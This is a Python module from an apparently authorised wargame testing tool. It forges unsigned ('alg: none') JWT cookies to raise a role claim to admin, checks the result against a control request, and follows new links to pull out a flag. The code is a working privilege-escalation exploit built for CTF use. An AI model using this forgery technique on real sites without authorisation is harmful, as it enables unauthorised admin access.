"""Created: 2026-09-24 16:30 KST.

Purpose: Validate an unsigned JWT role claim after an authorised wargame login.
Input: an in-memory HTTP session, scoped GET callback, and the login landing URL.
Output: bounded evidence observations and a flag response excerpt; no JWT is persisted.
Dependencies: Python standard library, requests session through the caller.
"""

from __future__ import annotations

import base64
import binascii
import hashlib
import json
import re
from html.parser import HTMLParser
from typing import Any, Callable
from urllib.parse import urljoin, urlparse


def _decode(segment: str) -> dict[str, Any] | None:
    try:
        value = json.loads(base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4)))
    except (ValueError, UnicodeDecodeError, binascii.Error):
        return None
    return value if isinstance(value, dict) else None


def _encode(value: dict[str, Any]) -> str:
    return base64.urlsafe_b64encode(json.dumps(value, separators=(",", ":")).encode()).decode().rstrip("=")


class _Links(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.hrefs: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if tag == "a":
            self.hrefs.extend(value for key, value in attrs if key == "href" and value)


def replay_unsigned_jwt(
    *,
    cookies: list[tuple[str, str]],
    landing_url: str,
    scoped_get: Callable[[str, dict[str, str]], Any | None],
) -> tuple[list[dict[str, Any]], str]:
    """Use at most four same-origin GETs; require a negative role control."""
    for cookie_name, token in cookies[:12]:
        parts = token.split(".")
        if len(parts) != 3:
            continue
        header, payload = _decode(parts[0]), _decode(parts[1])
        if not header or str(header.get("alg", "")).lower() != "none" or not isinstance(payload, dict):
            continue
        claim = next((name for name in ("role", "roles", "is_admin", "isadmin", "admin") if name in payload), None)
        if claim is None or isinstance(payload[claim], (dict, list)):
            continue

        def cookie_header(value: str) -> dict[str, str]:
            return {"Cookie": "; ".join(f"{name}={value if name == cookie_name else original}" for name, original in cookies)}

        def forged(role: str | bool) -> dict[str, str]:
            altered = dict(payload)
            altered[claim] = role
            return cookie_header(f"{_encode(header)}.{_encode(altered)}.")

        control_value: str | bool = False if isinstance(payload[claim], bool) else "sage_invalid_role"
        admin_value: str | bool = True if isinstance(payload[claim], bool) else "admin"
        original = scoped_get(landing_url, cookie_header(token))
        invalid = scoped_get(landing_url, forged(control_value))
        privileged = scoped_get(landing_url, forged(admin_value))
        if any(response is None for response in (original, invalid, privileged)):
            return [], ""
        baseline, negative, elevated_body = (str(response.text)[:200_000] for response in (original, invalid, privileged))
        if not (
            original.status_code == invalid.status_code == privileged.status_code == 200
            and baseline == negative
            and elevated_body != baseline
        ):
            return [], ""

        observation = {
            "type": "diff_finding",
            "value": "JWTAlgNone",
            "status": "confirmed",
            "confidence": 0.95,
            "rationale": "An unsigned JWT role change altered the same authenticated page while an invalid-role control matched the original response.",
            "signals": [
                "jwt_unsigned_role_replay",
                f"claim:{claim}",
                "status:200/200/200",
                f"baseline_sha256:{hashlib.sha256(baseline.encode()).hexdigest()}",
                f"invalid_sha256:{hashlib.sha256(negative.encode()).hexdigest()}",
                f"admin_sha256:{hashlib.sha256(elevated_body.encode()).hexdigest()}",
            ],
        }
        observations = [observation]
        baseline_links, elevated_links = _Links(), _Links()
        baseline_links.feed(baseline)
        elevated_links.feed(elevated_body)
        new_links = [urljoin(landing_url, href) for href in elevated_links.hrefs if href not in baseline_links.hrefs]
        origin = (urlparse(landing_url).scheme, urlparse(landing_url).netloc)
        for link in new_links:
            if (urlparse(link).scheme, urlparse(link).netloc) != origin or not re.search(r"flag|proof", urlparse(link).path, re.I):
                continue
            response = scoped_get(link, forged(admin_value))
            if response is None:
                break
            match = re.search(r"(?i)\b(?:flag|dh|dreamhack)\{[A-Za-z0-9_-]{1,100}\}", str(response.text))
            if response.status_code == 200 and match:
                observation["signals"].extend([
                    f"proof_path:{urlparse(link).path}",
                    f"proof_status:{response.status_code}",
                    f"proof_sha256:{hashlib.sha256(str(response.text).encode()).hexdigest()}",
                ])
                observations.extend([
                    {"type": "secret", "value": match.group(0), "confidence": 0.99},
                    {"type": "vuln", "value": "flag_like_secret_disclosed", "confidence": 0.99},
                    {"type": "capability", "value": "challenge_goal_reached", "confidence": 0.99},
                ])
                return observations, f"JWT role replay confirmed; flag response: {match.group(0)}"
            break
        return observations, "JWT role replay confirmed; no flag response observed"
    return [], ""
